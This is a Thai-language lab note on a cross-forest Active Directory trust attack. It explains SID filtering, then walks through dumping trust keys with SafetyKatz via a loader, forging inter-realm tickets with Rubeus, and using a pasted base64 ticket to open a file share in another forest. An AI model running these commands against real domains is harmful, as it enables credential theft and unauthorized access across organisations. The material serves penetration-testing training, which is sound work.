# Cross Trust Attack กลุ่มที่ 2 — ข้าม Forest

---

## ก่อนอื่นต้องเข้าใจความต่างจากกลุ่มที่ 1

---

## กลุ่มที่ 1 vs กลุ่มที่ 2

```
กลุ่มที่ 1 (Child → Parent)
→ อยู่ใน Forest เดียวกัน
→ ใช้ sIDHistory ได้
→ ได้สิทธิ์ Enterprise Admin เลย!

กลุ่มที่ 2 (Cross Forest)
→ ต่าง Forest กัน
→ ใช้ sIDHistory ไม่ได้!
→ ได้แค่สิทธิ์ที่ Trust อนุญาตเท่านั้น
```

---

## ทำไม sIDHistory ใช้ไม่ได้ข้าม Forest?

เพราะ Windows มีระบบป้องกันชื่อ **SID Filtering** ครับ

```
ภายใน Forest เดียวกัน → เชื่อถือ sIDHistory
ข้าม Forest            → SID Filtering บล็อก sIDHistory ทันที!
```

เปรียบเหมือน

```
ภายในบริษัทเดียวกัน  → บัตรพนักงานเก่าใช้ได้
ข้ามไปบริษัทอื่น     → บัตรพนักงานเก่าใช้ไม่ได้เลย
                        ต้องแสดงบัตรที่บริษัทนั้นยอมรับเท่านั้น
```

---

## Forest ในแล็บนี้

```
moneycorp.local
    └── dollarcorp.moneycorp.local  ← เราอยู่ตรงนี้
    
eurocorp.local                      ← เป้าหมาย
    └── eu.eurocorp.local
            └── eu-sql
```

มี External Trust ระหว่าง dollarcorp และ eurocorp ครับ

---

## เป้าหมายของกลุ่มที่ 2

```
ไม่ใช่การได้ DA ของ eurocorp ครับ!

แต่คือ → เข้าถึง SharedwithDCorp Share 
          บน DC ของ eurocorp.local
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — ดึง Trust Key ของ External Trust**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-trust /patch"
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::evasive-trust /patch" "exit"
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::evasive-trust /patch" "exit"
```


หรือ

```powershell
SafetyKatz.exe -Command '"lsadump::lsa /patch"'
```

→ ได้ **NTLM Hash ของ External Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/EUROCORP.LOCAL /rc4:8dcfee918b47ef114e831d49b53b7704 /domain:eurocorp.local /sid:S-1-5-21-719815819-3726368948-3917688648 /sids:S-1-5-21-335606122-960912869-3279953914-519 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/eurocorp.local /domain:eurocorp.local /rc4:8dcfee918b47ef114e831d49b53b7704 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL /rc4:163373571e6c3e09673010fd60accdf0 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL /aes256:964a5fd4834398c7760aa9c95cd7597e8494ce207abe16373d5be2e33338b92e /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

ค่าสำคัญครับ

```
/rc4  → NTLM Hash ของ External Trust Key
/sid  → SID ของ dollarcorp
/sids → SID ของ eurocorp ที่ Trust อนุญาต
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

|Entry|ใช้เมื่อไหร่|
|---|---|
|**[In] dollarcorp→eurocorp**|✅ ปลอมตั๋วไปโจมตี eurocorp (Obj.20)|
|[Out] eurocorp→dollarcorp|ถ้า eurocorp โจมตี dollarcorp กลับ|
|[In-1]|key เก่า ไม่ใช้แล้ว|
|[In] dollarcorp→moneycorp|ใช้สำหรับ Obj.18 (child→parent) คนละ objective|

---

**ขั้นที่ 3 — เอา Ticket ไปขอเข้าถึง eurocorp**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgs /service:cifs/eurocorp-dc.eurocorp.LOCAL /dc:eurocorp-dc.eurocorp.LOCAL /ptt /ticket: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
```

→ เข้าถึง SharedwithDCorp Share บน eurocorp ได้ครับ!

```
dir \\eurocorp-dc.eurocorp.local\SharedwithDCorp\
```

---

## เปรียบเทียบกลุ่มที่ 1 และ 2

```
กลุ่มที่ 1               กลุ่มที่ 2
Trust Key ภายใน Forest   Trust Key ข้าม Forest
ใช้ sIDHistory ได้        SID Filtering บล็อก
ได้ Enterprise Admin      ได้แค่ที่ Trust อนุญาต
```

---

## สรุปง่ายๆ

```
กลุ่มที่ 1 → เหมือนย้ายแผนก แต่ยังอยู่บริษัทเดิม
             บัตรเก่าใช้ได้ → ได้สิทธิ์สูงสุด

กลุ่มที่ 2 → ข้ามไปบริษัทอื่น
             บัตรเก่าใช้ไม่ได้ → ได้แค่ห้องที่เขาอนุญาต
```

---

อยากไปดูกลุ่มที่ 3 MSSQL Database Links ต่อเลยไหมครับ?